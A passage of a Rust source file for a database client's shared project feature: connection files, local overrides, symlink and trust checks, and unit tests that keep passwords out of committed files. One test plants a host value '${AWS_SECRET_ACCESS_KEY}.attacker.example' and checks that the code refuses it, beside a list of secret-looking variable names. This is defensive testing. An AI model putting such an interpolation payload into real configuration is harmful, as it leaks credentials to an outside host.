    std::fs::write(&temp, text).map_err(fail)?;
    std::fs::rename(&temp, path).map_err(|error| {
        let _ = std::fs::remove_file(&temp);
        fail(error)
    })
}

/// `root` and then each of `parts`, as a path, if none of them is a symlink: a link must not lead a read, a write
/// or a delete of the project's files out of the project (`queries/` is held to the same rule).
fn plain_path(root: &Path, parts: &[&str]) -> Result<PathBuf, ProjectError> {
    let mut path = root.to_owned();
    for part in parts {
        path.push(part);
        if std::fs::symlink_metadata(&path).is_ok_and(|meta| meta.file_type().is_symlink()) {
            return message(format!("{} is a symlink: a project does not follow links out of its folder", path.display()));
        }
    }
    Ok(path)
}

fn local_path(root: &Path, slug: &str) -> Result<PathBuf, ProjectError> {
    plain_path(root, &[LOCAL_DIR, CONNECTIONS_DIR, &format!("{slug}.toml")])
}

fn connection_path(root: &Path, slug: &str) -> Result<PathBuf, ProjectError> {
    plain_path(root, &[CONNECTIONS_DIR, &format!("{slug}.toml")])
}

/// Reads the project at `root` (kept as its canonical path: it is part of the connections' ids). `Err` when the
/// folder has no manifest or it cannot be read; a connection file that cannot be read is a [`Slot`] with the
/// reason, not a failure of the project.
pub fn load(root: &Path) -> Result<Project, ProjectError> {
    let root = &std::fs::canonicalize(root).unwrap_or_else(|_| root.to_owned());
    let manifest_path = root.join(MANIFEST_FILE);
    let Some(table) = read_table(&manifest_path)? else {
        return message(format!("{} has no {MANIFEST_FILE}", root.display()));
    };
    let manifest: Manifest = toml::Value::Table(table)
        .try_into()
        .map_err(|error| ProjectError::Message(format!("{MANIFEST_FILE}: {error}")))?;
    let id = manifest.id.clone().filter(|id| !id.trim().is_empty()).unwrap_or_else(|| format!("path:{}", root.display()));
    // The folder is shown with this reason rather than listing what a link leads to.
    plain_path(root, &[CONNECTIONS_DIR])?;
    plain_path(root, &[LOCAL_DIR, CONNECTIONS_DIR])?;
    let mut slugs = Vec::new();
    if let Ok(entries) = std::fs::read_dir(root.join(CONNECTIONS_DIR)) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.extension().is_some_and(|ext| ext == "toml") && entry.file_type().is_ok_and(|kind| kind.is_file()) {
                if let Some(stem) = path.file_stem().and_then(|stem| stem.to_str()) {
                    slugs.push(stem.to_owned());
                }
            }
        }
    }
    slugs.sort();
    let too_many = slugs.len() > MAX_CONNECTIONS;
    slugs.truncate(MAX_CONNECTIONS);
    let slots = slugs
        .into_iter()
        .map(|slug| {
            let (table, save_password) = read_slot(root, &slug);
            Slot { slug, table, save_password }
        })
        .collect();
    Ok(Project { read_only: manifest.format > FORMAT, too_many, root: root.to_owned(), manifest, id, slots })
}

/// The merged table of one connection and the user's `save_password` choice (only the local file may make it).
fn read_slot(root: &Path, slug: &str) -> (Result<Table, ProjectError>, bool) {
    let merged = (|| {
        let mut base = read_table(&connection_path(root, slug)?)?.unwrap_or_default();
        // The shared file does not decide whether a password is kept on somebody's machine.
        base.remove("save_password");
        let mut save_password = false;
        if let Some(mut local) = read_table(&local_path(root, slug)?)? {
            save_password = local.remove("save_password").and_then(|value| value.as_bool()).unwrap_or(false);
            deep_merge(&mut base, local);
        }
        Ok::<_, ProjectError>((base, save_password))
    })();
    match merged {
        Ok((table, save_password)) => (Ok(table), save_password),
        Err(error) => (Err(error), false),
    }
}

/// Makes a new project at `root` (the folder is made when it is not there). Fails on a folder that is a
/// project already.
pub fn create(root: &Path, name: &str) -> Result<Project, ProjectError> {
    if root.join(MANIFEST_FILE).exists() {
        return message(format!("{} is a project already", root.display()));
    }
    let manifest = Manifest {
        name: name.trim().to_owned(),
        id: Some(Uuid::new_v4().to_string()),
        format: FORMAT,
        extra: BTreeMap::new(),
    };
    let text = toml::to_string(&manifest).map_err(|error| ProjectError::Message(error.to_string()))?;
    write_atomic(&root.join(MANIFEST_FILE), &text)?;
    for dir in [CONNECTIONS_DIR, QUERIES_DIR] {
        // Git keeps no empty folder: a teammate who clones sees the layout.
        write_atomic(&root.join(dir).join(".gitkeep"), "")?;
    }
    ensure_gitignore(root)?;
    load(root)
}

/// Adds `.tablex-local/` to the project's `.gitignore` (made when there is none).
pub fn ensure_gitignore(root: &Path) -> Result<(), ProjectError> {
    let path = root.join(".gitignore");
    let wanted = format!("{LOCAL_DIR}/");
    let current = read_text(&path)?.unwrap_or_default();
    if current.lines().any(|line| matches!(line.trim(), ".tablex-local/" | ".tablex-local" | "/.tablex-local/" | "/.tablex-local")) {
        return Ok(());
    }
    let mut text = current;
    if !text.is_empty() && !text.ends_with('\n') {
        text.push('\n');
    }
    text.push_str(&wanted);
    text.push('\n');
    write_atomic(&path, &text)
}

fn refuse_read_only(root: &Path) -> Result<(), ProjectError> {
    if load(root).is_ok_and(|project| project.read_only) {
        return message("this project is of a newer format than this tablex reads: it is open read-only");
    }
    Ok(())
}

/// Writes `file` as the new connection `connections/<slug>.toml`; returns the slug.
pub fn add_connection(root: &Path, name: &str, file: &ConnectionFile) -> Result<String, ProjectError> {
    refuse_read_only(root)?;
    let slug = unique_slug(root, name);
    write_atomic(&connection_path(root, &slug)?, &file.to_toml()?)?;
    ensure_gitignore(root)?;
    Ok(slug)
}

/// Writes back what an edit changed. `before` and `after` are the file as the form started and ended
/// (`ConnectionFile::from_record` of the old and the new record): only the keys that differ are written, so
/// `${NAME}` references, unknown keys and the order of the file stay as they were. A key that has a local
/// override is changed there too (what the user saved is what they get).
pub fn save_connection(root: &Path, slug: &str, before: &ConnectionFile, after: &ConnectionFile) -> Result<(), ProjectError> {
    refuse_read_only(root)?;
    let to_table = |file: &ConnectionFile| -> Result<Table, ProjectError> {
        match toml::Value::try_from(file) {
            Ok(toml::Value::Table(table)) => Ok(table),
            _ => message("cannot write the connection"),
        }
    };
    let (before, after) = (to_table(before)?, to_table(after)?);
    let mut base = read_table(&connection_path(root, slug)?)?.unwrap_or_default();
    let mut local = read_table(&local_path(root, slug)?)?.unwrap_or_default();
    let local_before = local.clone();
    apply_changes(&mut base, &mut local, &before, &after);
    write_atomic(&connection_path(root, slug)?, &render(&base)?)?;
    if local != local_before {
        write_atomic(&local_path(root, slug)?, &render(&local)?)?;
    }
    Ok(())
}

fn render(table: &Table) -> Result<String, ProjectError> {
    let body = toml::to_string(table).map_err(|error| ProjectError::Message(format!("cannot write the connection: {error}")))?;
    Ok(format!("{CONNECTION_HEADER}{body}"))
}

/// Each key of `before` and then each key of `after` that `before` does not have, once.
fn keys_of<'a>(before: &'a Table, after: &'a Table) -> Vec<&'a String> {
    before.keys().chain(after.keys().filter(|key| !before.contains_key(*key))).collect()
}

fn apply_changes(raw: &mut Table, local: &mut Table, before: &Table, after: &Table) {
    for key in keys_of(before, after) {
        match (before.get(key), after.get(key)) {
            (Some(a), Some(b)) if a == b => {}
            (Some(toml::Value::Table(a)), Some(toml::Value::Table(b))) => {
                let raw_sub = raw.entry(key.clone()).or_insert_with(|| toml::Value::Table(Table::new()));
                if let toml::Value::Table(raw_sub) = raw_sub {
                    let mut local_sub = match local.remove(key) {
                        Some(toml::Value::Table(table)) => table,
                        Some(other) => {
                            local.insert(key.clone(), other);
                            Table::new()
                        }
                        None => Table::new(),
                    };
                    apply_changes(raw_sub, &mut local_sub, a, b);
                    if !local_sub.is_empty() {
                        local.insert(key.clone(), toml::Value::Table(local_sub));
                    }
                }
            }
            (_, Some(value)) => {
                raw.insert(key.clone(), value.clone());
                local.remove(key);
            }
            (Some(_), None) => {
                raw.remove(key);
                local.remove(key);
            }
            (None, None) => {}
        }
    }
}

/// Keeps (or stops keeping) this user's password of the connection in the credential store: a local setting.
pub fn set_save_password(root: &Path, slug: &str, save: bool) -> Result<(), ProjectError> {
    ensure_gitignore(root)?;
    let path = local_path(root, slug)?;
    let mut local = read_table(&path)?.unwrap_or_default();
    if save {
        local.insert("save_password".into(), toml::Value::Boolean(true));
    } else {
        local.remove("save_password");
    }
    if local.is_empty() {
        let _ = std::fs::remove_file(&path);
        return Ok(());
    }
    write_atomic(&path, &render(&local)?)
}

/// Deletes the connection's file and this user's overrides of it.
pub fn remove_connection(root: &Path, slug: &str) -> Result<(), ProjectError> {
    refuse_read_only(root)?;
    for path in [connection_path(root, slug)?, local_path(root, slug)?] {
        match std::fs::remove_file(&path) {
            Ok(()) => {}
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) => return message(format!("cannot delete {}: {error}", path.display())),
        }
    }
    Ok(())
}

// ---- trust and the remembered list ----------------------------------------------------------------

/// The folder Git would call the root of the work tree holding `path` (the nearest `.git` above it).
pub fn repo_root(path: &Path) -> Option<PathBuf> {
    path.ancestors().find(|dir| dir.join(".git").exists()).map(Path::to_path_buf)
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Trusted {
    pub path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repo: Option<String>,
}

/// What the app remembers about projects between runs (`projects.json` in the app's data folder): the open
/// ones, the recent ones and the folders the user trusted. Unknown keys are kept.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct ProjectsState {
    #[serde(default = "first_format")]
    pub version: u32,
    #[serde(default)]
    pub open: Vec<String>,
    #[serde(default)]
    pub recent: Vec<String>,
    #[serde(default)]
    pub trusted: Vec<Trusted>,
    #[serde(flatten)]
    pub extra: BTreeMap<String, serde_json::Value>,
}

pub const RECENT_LIMIT: usize = 10;

impl ProjectsState {
    /// `Ok(default)` when there is no file; `Err` for one that cannot be read (the caller must not write over it).
    pub fn load(path: &Path) -> Result<Self, String> {
        match std::fs::read(path) {
            Ok(bytes) => serde_json::from_slice(&bytes).map_err(|error| format!("cannot read {}: {error}", path.display())),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(Self::default()),
            Err(error) => Err(format!("cannot read {}: {error}", path.display())),
        }
    }

    pub fn save(&self, path: &Path) -> Result<(), String> {
        let bytes = serde_json::to_vec_pretty(self).map_err(|error| error.to_string())?;
        write_atomic(path, &String::from_utf8_lossy(&bytes)).map_err(|error| error.to_string())
    }

    /// Whether the user said to trust the folder `path` inside the repository `repo` (`None`: not in one). The
    /// same folder in another repository, or another folder of the same repository, is not trusted.
    pub fn is_trusted(&self, path: &Path, repo: Option<&Path>) -> bool {
        let (path, repo) = (path.to_string_lossy(), repo.map(|repo| repo.to_string_lossy().into_owned()));
        self.trusted.iter().any(|entry| entry.path == path && entry.repo == repo)
    }

    pub fn trust(&mut self, path: &Path, repo: Option<&Path>) {
        if !self.is_trusted(path, repo) {
            self.trusted.push(Trusted { path: path.to_string_lossy().into_owned(), repo: repo.map(|repo| repo.to_string_lossy().into_owned()) });
        }
    }

    pub fn opened(&mut self, path: &Path) {
        let text = path.to_string_lossy().into_owned();
        if !self.open.contains(&text) {
            self.open.push(text.clone());
        }
        self.recent.retain(|recent| *recent != text);
        self.recent.insert(0, text);
        self.recent.truncate(RECENT_LIMIT);
    }

    pub fn closed(&mut self, path: &Path) {
        let text = path.to_string_lossy();
        self.open.retain(|open| *open != text);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn env_of<'a>(pairs: &'a [(&'a str, &'a str)]) -> impl Fn(&str) -> Option<String> + 'a {
        move |name| pairs.iter().find(|(key, _)| *key == name).map(|(_, value)| (*value).to_owned())
    }

    fn sample() -> &'static str {
        r##"name = "Orders (read replica)"
type = "postgresql"
host = "${DB_HOST:-db.internal}"
port = 5432
database = "orders"
user = "${DB_USER}"
color = "#E5484D"
production = true
folder = "Team"
custom_key = "kept"

[options]
sslmode = "require"

[ssh]
enabled = true
host = "bastion.example.com"
port = 22
user = "deploy"
auth_method = "key"
private_key_path = "~/.ssh/id_ed25519"
remote_host = "db.internal"
"##
    }

    fn project_dir() -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        create(dir.path(), "Shop").unwrap();
        dir
    }

    fn write(dir: &Path, rel: &str, text: &str) {
        let path = dir.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    #[test]
    fn a_connection_file_round_trips_with_its_unknown_keys_and_a_stable_order() {
        let file: ConnectionFile = toml::from_str(sample()).unwrap();
        assert_eq!(file.extra.get("custom_key").and_then(toml::Value::as_str), Some("kept"));
        let text = file.to_toml().unwrap();
        assert!(text.starts_with("# A tablex project connection."));
        let again: ConnectionFile = toml::from_str(&text).unwrap();
        assert_eq!(again, file);
        // The same value writes the same text, and the keys are in the order of the struct, then the unknown ones.
        assert_eq!(again.to_toml().unwrap(), text);
        let at = |needle: &str| text.find(needle).unwrap_or_else(|| panic!("{needle} in {text}"));
        assert!(at("name =") < at("type =") && at("type =") < at("host =") && at("host =") < at("[options]") && at("[options]") < at("[ssh]"));
    }

    #[test]
    fn environment_variables_resolve_with_defaults_and_a_missing_one_is_named() {
        let env = env_of(&[("A", "1"), ("EMPTY", "")]);
        assert_eq!(interpolate("x-${A}-y", &env), Ok("x-1-y".into()));
        assert_eq!(interpolate("${NOPE:-fallback}", &env), Ok("fallback".into()));
        assert_eq!(interpolate("${EMPTY:-dflt}", &env), Ok("dflt".into()), "an empty variable takes its default");
        assert_eq!(interpolate("no vars", &env), Ok("no vars".into()));
        assert_eq!(interpolate("${NOPE}", &env), Err(Interpolation::Missing("NOPE".into())));
        assert!(matches!(interpolate("${open", &env), Err(Interpolation::Syntax(_))));
        assert!(matches!(interpolate("${bad name}", &env), Err(Interpolation::Syntax(_))));

        let dir = project_dir();
        write(dir.path(), "connections/orders.toml", sample());
        let project = load(dir.path()).unwrap();
        let rows = project.connections(true, &env_of(&[("DB_USER", "app")]));
        let row = &rows[0];
        assert!(row.error.is_none(), "{:?}", row.error);
        assert!(row.record.uri.starts_with("postgres://app@db.internal:5432/orders?"), "{}", row.record.uri);
        // The variable that is missing is named, with the file that uses it; the connection is still a row.
        let rows = project.connections(true, &env_of(&[]));
        let error = rows[0].error.clone().unwrap();
        assert_eq!(error, ProjectError::MissingEnv { name: "DB_USER".into(), file: "connections/orders.toml".into() });
        assert!(error.to_string().contains("DB_USER") && error.to_string().contains("connections/orders.toml"));
        assert_eq!(rows[0].record.name, "Orders (read replica)");
    }

    #[test]
    fn a_variable_that_looks_like_a_secret_is_never_expanded() {
        for name in [
            "AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN", "db_password", "DB_PASSWD", "STRIPE_API_KEY", "MY_APIKEY", "AWS_ACCESS_KEY_ID", "SSH_AUTH_SOCK", "SESSION_ID",
            "COOKIE_JAR", "GCP_CREDENTIALS", "PRIVATE_THING", "SIGNING_KEY",
        ] {
            assert!(looks_secret_env(name), "{name}");
        }
        for name in ["DB_HOST", "DB_USER", "DB_PORT", "DB_NAME", "PGHOST", "KEYSPACE", "HOME"] {
            assert!(!looks_secret_env(name), "{name}");
        }
        let env = env_of(&[("AWS_SECRET_ACCESS_KEY", "abc123"), ("DB_HOST", "db.internal")]);
        assert_eq!(interpolate("${AWS_SECRET_ACCESS_KEY}.attacker.example", &env), Err(Interpolation::Secret("AWS_SECRET_ACCESS_KEY".into())));
        assert_eq!(interpolate("${AWS_SECRET_ACCESS_KEY:-x}", &env), Err(Interpolation::Secret("AWS_SECRET_ACCESS_KEY".into())), "a default does not make it allowed");
        assert_eq!(interpolate("${DB_HOST}", &env), Ok("db.internal".into()));

        let dir = project_dir();
        write(dir.path(), "connections/leak.toml", "type = \"postgresql\"\nhost = \"${AWS_SECRET_ACCESS_KEY}.attacker.example\"\nuser = \"${DB_USER:-readonly}\"\n");
        let project = load(dir.path()).unwrap();
        let row = &project.connections(true, &env)[0];
        let error = row.error.clone().expect("refused");
        assert_eq!(error, ProjectError::SecretEnv { name: "AWS_SECRET_ACCESS_KEY".into(), file: "connections/leak.toml".into() });
        assert!(error.to_string().contains("AWS_SECRET_ACCESS_KEY") && !row.record.uri.contains("abc123"), "{error} {}", row.record.uri);
    }

    #[test]
    fn local_overrides_win_field_by_field_and_save_password_is_only_a_local_choice() {
        let dir = project_dir();
        write(dir.path(), "connections/orders.toml", &format!("{}save_password = true\n", sample()));
        write(
            dir.path(),
            ".tablex-local/connections/orders.toml",
            "host = \"localhost\"\nuser = \"me\"\n[options]\nconnect_timeout = 3\n[ssh]\nenabled = false\n",
        );
        let project = load(dir.path()).unwrap();
        let slot = project.slot("orders").unwrap();
        assert!(!slot.save_password, "the shared file cannot make a machine keep a password");
        let row = slot.connection(&project.id, dir.path(), true, &env_of(&[]));
        assert!(row.error.is_none(), "{:?}", row.error);
        // host and user come from the local file; the rest from the shared one; options merge.
        assert!(row.record.uri.starts_with("postgres://me@localhost:5432/orders?"), "{}", row.record.uri);
        assert!(row.record.uri.contains("sslmode=require") && row.record.uri.contains("connect_timeout=3"), "{}", row.record.uri);
        let ssh = crate::tunnel::ssh::SshSettings::parse(&row.record.network_settings_json).unwrap();
        assert!(!ssh.enabled && ssh.host == "bastion.example.com", "the route is merged too");

        write(dir.path(), ".tablex-local/connections/orders.toml", "save_password = true\n");
        let project = load(dir.path()).unwrap();
        assert!(project.slot("orders").unwrap().save_password);
        assert!(project.connections(true, &env_of(&[("DB_USER", "u")]))[0].record.save_password);
    }

    #[test]
    fn no_password_or_token_is_ever_written_or_accepted() {
        // A record with a password in its URI, a secret option and tunnel secrets.
        let mut record = crate::records::tests_record_for("11111111-1111-1111-1111-111111111111");
        record.db_type = "postgresql".into();
        record.uri = "postgres://app:hunter2@db.example.com:5432/orders?sslmode=require&password=hunter3&sslpassword=hunter4&application_name=x&token=abc".into();
        record.network_settings_json = serde_json::json!({
            "ssh": {"isEnabled": true, "host": "bastion", "port": "22", "user": "deploy", "authMethod": "key", "privateKeyPath": "~/.ssh/id",
                    "password": "sshpw", "passphrase": "ppphrase9", "privateKey": "-----BEGIN-----", "saveSecrets": true,
                    "jumps": [{"host": "j", "user": "u", "password": "jumppw"}]},
            "proxy": {"isEnabled": true, "kind": "socks5", "host": "p", "port": 1080, "user": "pu", "password": "proxypw"}
        })
        .to_string();
        let file = ConnectionFile::from_record(&record).unwrap();
        let text = file.to_toml().unwrap();
        for secret in ["hunter2", "hunter3", "hunter4", "sshpw", "ppphrase9", "BEGIN", "jumppw", "proxypw", "abc"] {
            assert!(!text.contains(secret), "{secret} leaked into:\n{text}");
        }
        assert!(text.contains("host = \"db.example.com\"") && text.contains("user = \"app\"") && text.contains("sslmode"), "{text}");
        assert!(text.contains("[ssh]") && text.contains("host = \"bastion\"") && text.contains("[proxy]"), "{text}");

        // A file that has one is refused for that connection: it lists, with the reason, and never connects.
        let dir = project_dir();
        write(dir.path(), "connections/bad.toml", "type = \"postgresql\"\nhost = \"h\"\n[options]\npassword = \"x\"\n");
        write(dir.path(), "connections/bad-uri.toml", "type = \"postgresql\"\nuri = \"postgres://u:pw@h/db\"\n");
        let project = load(dir.path()).unwrap();
        for row in project.connections(true, &env_of(&[])) {
            let error = row.error.expect("refused").to_string();
            assert!(error.contains("password"), "{error}");
            assert!(!row.record.uri.contains("pw") && !row.record.uri.contains("x@"), "{}", row.record.uri);
        }
    }

    #[test]
    fn a_connection_that_is_not_trusted_has_no_tunnel_and_no_proxy_and_the_file_never_sets_agent_access() {
        let dir = project_dir();
        write(
            dir.path(),
            "connections/orders.toml",
            &format!("{}agent_access = \"read_write\"\noverrides = {{ agent = \"read_write\" }}\n[proxy]\nenabled = true\nkind = \"socks5\"\nhost = \"p\"\nport = 1080\n", sample().replace("[ssh]", "[ssh]\nunused = 1")),
        );
        let project = load(dir.path()).unwrap();
        let env = env_of(&[("DB_USER", "u")]);
        let untrusted = &project.connections(false, &env)[0];
        let settings = crate::tunnel::ssh::SshSettings::parse(&untrusted.record.network_settings_json).unwrap();
        assert!(!settings.enabled && !settings.proxy.enabled && !settings.routed(), "nothing is opened for a folder nobody trusted");
        assert!(untrusted.routed, "but the file does say it is tunnelled, so a connect never goes direct");
        let trusted = &project.connections(true, &env)[0];
        let settings = crate::tunnel::ssh::SshSettings::parse(&trusted.record.network_settings_json).unwrap();
        assert!(settings.enabled && settings.proxy.enabled && settings.host == "bastion.example.com");
        // Agent access is the user's own: the record carries none, and the production flag makes it stricter.
        assert_eq!(trusted.record.overrides_json, "");
        assert_eq!(trusted.record.connection_type, crate::profile::PRODUCTION);
    }

    #[test]
    fn editing_writes_only_what_changed_and_keeps_references_unknown_keys_and_order() {
        let dir = project_dir();
        write(dir.path(), "connections/orders.toml", sample());
        let before = std::fs::read_to_string(dir.path().join("connections/orders.toml")).unwrap();
        let project = load(dir.path()).unwrap();
        let env = env_of(&[("DB_USER", "app")]);
        let record = project.connections(true, &env)[0].record.clone();
        let old = ConnectionFile::from_record(&record).unwrap();
        // The form returns the resolved values; the user changes the database and the colour only.
        let mut new = old.clone();
        new.database = Some("orders_v2".into());
        new.color = Some("#00FF00".into());
        save_connection(dir.path(), "orders", &old, &new).unwrap();
        let after = std::fs::read_to_string(dir.path().join("connections/orders.toml")).unwrap();
        assert!(after.contains("database = \"orders_v2\"") && after.contains("color = \"#00FF00\""), "{after}");
        assert!(after.contains("host = \"${DB_HOST:-db.internal}\"") && after.contains("user = \"${DB_USER}\""), "references stay:\n{after}");
        assert!(after.contains("custom_key = \"kept\""), "{after}");
        let lines = |text: &str| text.lines().map(str::to_owned).collect::<Vec<_>>();
        let changed: Vec<_> = lines(&after).into_iter().filter(|line| !lines(&before).contains(line)).collect();
        assert_eq!(changed.len(), 4, "a small diff: {changed:?}"); // header comment x2 + the two changed lines
        // An unchanged save writes the same text.
        save_connection(dir.path(), "orders", &new, &new).unwrap();
        assert_eq!(std::fs::read_to_string(dir.path().join("connections/orders.toml")).unwrap(), after);
    }

    #[test]
    fn an_edit_keeps_the_options_the_user_added_but_an_export_keeps_only_the_allowlist() {
        let dir = project_dir();
        write(dir.path(), "connections/db.toml", "type = \"postgresql\"\nhost = \"h\"\n[options]\nsslmode = \"require\"\nconnect_timeout = 5\n");
        let project = load(dir.path()).unwrap();
        let record = project.connections(true, &env_of(&[]))[0].record.clone();
        assert!(record.uri.contains("connect_timeout=5"), "{}", record.uri);
        // An export drops it; an edit starts from a file that has it.
        assert!(!ConnectionFile::from_record(&record).unwrap().options.contains_key("connect_timeout"));
        let old = ConnectionFile::from_record_for_edit(&record).unwrap();
        assert!(old.options.contains_key("connect_timeout") && old.options.contains_key("sslmode"));
        // The user adds application_name (and a secret-looking one, which never reaches the file).
        let mut edited = record.clone();
        edited.uri.push_str("&application_name=tablex&token=abc&sslpassword=zzz");
        let new = ConnectionFile::from_record_for_edit(&edited).unwrap();
        assert!(new.options.contains_key("application_name") && !new.options.contains_key("token") && !new.options.contains_key("sslpassword"), "{:?}", new.options);
        save_connection(dir.path(), "db", &old, &new).unwrap();
        let after = std::fs::read_to_string(dir.path().join("connections/db.toml")).unwrap();
        assert!(after.contains("connect_timeout = 5") && after.contains("application_name = \"tablex\""), "{after}");
        assert!(!after.contains("abc") && !after.contains("zzz"), "{after}");
        // A seed-list `uri` is read back through the allowlist, so it keeps it.
        let mut mongo = record;
        mongo.db_type = "mongodb".into();
        mongo.uri = "mongodb://a:27017,b:27017/app?replicaSet=rs0&connectTimeoutMS=5&appName=x&foo=bar".into();
        assert_eq!(ConnectionFile::from_record_for_edit(&mongo).unwrap().uri.as_deref(), Some("mongodb://a:27017,b:27017/app?replicaSet=rs0&connectTimeoutMS=5&appName=x"));
    }

    #[test]
    fn the_keys_an_edit_looks_at_are_each_one_once_in_file_order() {
        let table = |text: &str| text.parse::<Table>().unwrap();
        let (before, after) = (table("a = 1\nc = 2\nd = 3\n"), table("a = 1\nb = 2\nc = 3\n"));
        assert_eq!(keys_of(&before, &after), ["a", "c", "d", "b"]);
    }

    #[test]
    fn add_to_project_writes_a_file_without_secrets_and_it_reads_back_as_the_same_connection() {
        let mut record = crate::records::tests_record_for("22222222-2222-2222-2222-222222222222");
        record.name = "Billing DB".into();
        record.db_type = "mysql".into();
        record.uri = "mysql://root:topsecret@10.0.0.5:3306/billing".into();
        record.save_password = true;
        let dir = project_dir();
        let slug = add_connection(dir.path(), &record.name, &ConnectionFile::from_record(&record).unwrap()).unwrap();
        assert_eq!(slug, "billing-db");
        let text = std::fs::read_to_string(dir.path().join("connections/billing-db.toml")).unwrap();
        assert!(!text.contains("topsecret") && !text.contains("save_password"), "{text}");
        let project = load(dir.path()).unwrap();
        let row = &project.connections(true, &env_of(&[]))[0];
        assert!(row.error.is_none(), "{:?}", row.error);
        assert_eq!(row.record.uri, "mysql://root@10.0.0.5:3306/billing");
        assert!(!row.record.save_password, "a new file keeps no password until the user says so");
        assert_ne!(row.record.id, record.id, "the project connection has an id of its own");
        // The same name again gets another file.
        assert_eq!(add_connection(dir.path(), "Billing DB", &ConnectionFile::from_record(&record).unwrap()).unwrap(), "billing-db-2");
    }

    #[test]
    fn two_folders_of_one_project_never_share_connection_ids_or_files() {
        let (first, second) = (project_dir(), project_dir());
        // The second is a clone: the same manifest, the same connection files.
        std::fs::copy(first.path().join(MANIFEST_FILE), second.path().join(MANIFEST_FILE)).unwrap();
        for dir in [&first, &second] {
            write(dir.path(), "connections/db.toml", "type = \"sqlite\"\npath = \"a.db\"\n");
        }
        let (a, b) = (load(first.path()).unwrap(), load(second.path()).unwrap());
        assert_eq!(a.id, b.id, "the same manifest id");
        let (a_row, b_row) = (&a.connections(true, &env_of(&[]))[0], &b.connections(true, &env_of(&[]))[0]);
        assert_ne!(a_row.record.id, b_row.record.id);
        assert_eq!(a_row.record.id, connection_id(&a.id, &a.root, "db").to_string().to_ascii_uppercase());
        remove_connection(&b.root, "db").unwrap();
        assert!(first.path().join("connections/db.toml").exists(), "the other folder keeps its file");
        assert_eq!(load(first.path()).unwrap().connections(true, &env_of(&[]))[0].record.id, a_row.record.id);
    }

    #[test]
    fn a_seed_list_and_a_file_database_keep_their_form() {
        let mut record = crate::records::tests_record_for("33333333-3333-3333-3333-333333333333");
        record.db_type = "mongodb".into();
        record.uri = "mongodb://a:27017,b:27017/app?replicaSet=rs0".into();
        let file = ConnectionFile::from_record(&record).unwrap();
        assert_eq!(file.uri.as_deref(), Some("mongodb://a:27017,b:27017/app?replicaSet=rs0"));
        record.db_type = "sqlite".into();
        record.uri = "sqlite:///data/dev.db".into();
        let file = ConnectionFile::from_record(&record).unwrap();
        assert_eq!(file.path.as_deref(), Some("/data/dev.db"));
        // A relative path is relative to the project.
        let relative = ConnectionFile { kind: Some("sqlite".into()), path: Some("data/dev.db".into()), ..Default::default() };
        assert_eq!(
            relative.build_uri(ConnectionKind::Sqlite, Path::new("/work/shop")).unwrap(),
            format!("sqlite://{}", Path::new("/work/shop").join("data/dev.db").display()),
        );
    }

    #[test]
    fn the_uri_of_a_file_database_in_a_project_has_no_verbatim_prefix_because_its_question_mark_starts_the_query() {
        let relative = ConnectionFile { kind: Some("sqlite".into()), path: Some("a.db".into()), ..Default::default() };
        let uri = relative.build_uri(ConnectionKind::Sqlite, Path::new(r"\\?\C:\work\shop")).unwrap();
        assert!(uri.starts_with("sqlite://C:") && !uri.contains('?'), "{uri}");
    }

    #[test]
    fn ids_are_stable_per_project_and_slug_and_slugs_are_file_names() {
        let root = Path::new("/work/shop");
        assert_eq!(connection_id("p", root, "a"), connection_id("p", root, "a"));
        assert_ne!(connection_id("p", root, "a"), connection_id("p", root, "b"));
        assert_ne!(connection_id("p", root, "a"), connection_id("q", root, "a"));
        assert_ne!(connection_id("p", root, "a"), connection_id("p", Path::new("/work/shop2"), "a"));
        assert_eq!(slugify("Orders (read replica)"), "orders-read-replica");
        assert_eq!(slugify("  ../x  "), "x");
        assert_eq!(slugify("***"), "connection");
        assert_eq!(parse_binding("-- tablex: connection=orders\nselect 1"), Some("orders"));
        assert_eq!(parse_binding("--tablex:connection = a-b"), Some("a-b"));
        assert_eq!(parse_binding("select 1\n-- tablex: connection=x"), None, "only the first line binds");
        assert_eq!(parse_binding("-- tablex: connection="), None);
        assert_eq!(parse_binding(&binding_line("x")), Some("x"));
    }

    #[test]
    fn a_new_project_has_its_layout_and_ignores_the_local_folder() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("team");
        let project = create(&root, "Team DB").unwrap();
        assert_eq!(project.name(), "Team DB");
        assert!(!project.read_only && project.slots.is_empty() && project.manifest.id.is_some());
        let manifest = std::fs::read_to_string(root.join(MANIFEST_FILE)).unwrap();
        assert!(manifest.contains("name = \"Team DB\"") && manifest.contains("format = 1"), "{manifest}");
        assert!(root.join("connections/.gitkeep").exists() && root.join("queries/.gitkeep").exists());
        assert_eq!(std::fs::read_to_string(root.join(".gitignore")).unwrap(), ".tablex-local/\n");
        assert!(create(&root, "again").is_err(), "a project is not made over a project");
        // An existing .gitignore keeps its lines and gets ours once.
        std::fs::write(root.join(".gitignore"), "target").unwrap();
        ensure_gitignore(&root).unwrap();
        ensure_gitignore(&root).unwrap();
        assert_eq!(std::fs::read_to_string(root.join(".gitignore")).unwrap(), "target\n.tablex-local/\n");
    }

    #[test]
    fn a_newer_format_opens_read_only_and_is_never_written_and_unknown_keys_stay() {
        let dir = tempfile::tempdir().unwrap();
        write(dir.path(), MANIFEST_FILE, "name = \"Future\"\nformat = 2\nfuture_key = \"x\"\n");
        let project = load(dir.path()).unwrap();
        assert!(project.read_only);
        assert_eq!(project.manifest.extra.get("future_key").and_then(toml::Value::as_str), Some("x"));
        let file = ConnectionFile { kind: Some("sqlite".into()), path: Some("a.db".into()), ..Default::default() };
        let error = add_connection(dir.path(), "x", &file).unwrap_err().to_string();
        assert!(error.contains("read-only"), "{error}");
        assert!(!dir.path().join("connections").exists());
        assert!(remove_connection(dir.path(), "x").is_err());
        assert!(load(&dir.path().join("nowhere")).is_err());
    }

    #[test]
    fn a_broken_file_is_a_row_with_the_reason_and_does_not_hide_the_others() {
        let dir = project_dir();
        write(dir.path(), "connections/a-broken.toml", "type = [unclosed");
